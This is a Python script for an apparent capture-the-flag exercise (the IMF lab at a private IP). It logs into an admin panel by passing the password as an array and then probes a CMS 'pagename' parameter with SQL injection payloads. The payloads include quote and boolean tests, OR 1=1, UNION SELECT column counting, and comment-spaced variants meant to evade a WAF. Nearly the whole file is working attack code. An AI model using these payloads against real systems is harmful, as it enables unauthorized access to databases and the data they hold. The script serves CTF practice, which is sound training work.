#!/usr/bin/env python3
"""IMF CTF - SQL injection debug"""
import requests, re, urllib.parse

s = requests.Session()
r = s.post('http://192.168.1.113/imfadministrator/', data={'user': 'rmichaels', 'pass[]': ''})
print(f"Login: {'flag3' in r.text}")

# Test basic injection - raw request without auto-encoding
base = 'http://192.168.1.113/imfadministrator/cms.php?pagename='

# Test 1: Normal
r = s.get(base + 'home')
print(f"\n1. Normal 'home': Warning={'Warning' in r.text}, len={len(r.text)}")

# Test 2: Single quote
r = s.get(base + "home'")
print(f"2. Quote home': Warning={'Warning' in r.text}")

# Test 3: home' AND '1'='1
r = s.get(base + "home' AND '1'='1")
print(f"3. home' AND '1'='1: Warning={'Warning' in r.text}, len={len(r.text)}")

# Test 4: home' AND '1'='2
r = s.get(base + "home' AND '1'='2")
print(f"4. home' AND '1'='2: Warning={'Warning' in r.text}, len={len(r.text)}")

# Test 5: numeric - home' OR 1=1-- -
r = s.get(base + "home' OR 1=1-- -")
print(f"5. home' OR 1=1-- -: Warning={'Warning' in r.text}, len={len(r.text)}")
body = re.search(r'<br /><br/>(.*?)</body>', r.text, re.DOTALL)
if body: print(f"   Body: {body.group(1)[:200]}")

# Test 6: Different column counts for UNION
for n in range(1, 6):
    cols = ','.join(['null'] * n)
    payload = f"home' UNION SELECT {cols}-- -"
    r = s.get(base + payload)
    has_warn = 'Warning' in r.text
    body = re.search(r'<br /><br/>(.*?)</body>', r.text, re.DOTALL)
    body_text = body.group(1)[:100] if body else 'NO BODY'
    print(f"6.{n}. UNION {n} nulls: Warning={has_warn}, body={body_text}")

# Test 7: Try with space variants (bypass WAF)
for n in range(1, 6):
    cols = ','.join(['null'] * n)
    payload = f"home'/**/UNION/**/SELECT/**/{cols}--+-"
    r = s.get(base + payload)
    has_warn = 'Warning' in r.text
    print(f"7.{n}. UNION/**/ {n} nulls: Warning={has_warn}")

# Test 8: Check if pagedata displayed for normal query
r = s.get(base + 'home')
print(f"\n8. Full response body for 'home':")
print(r.text)
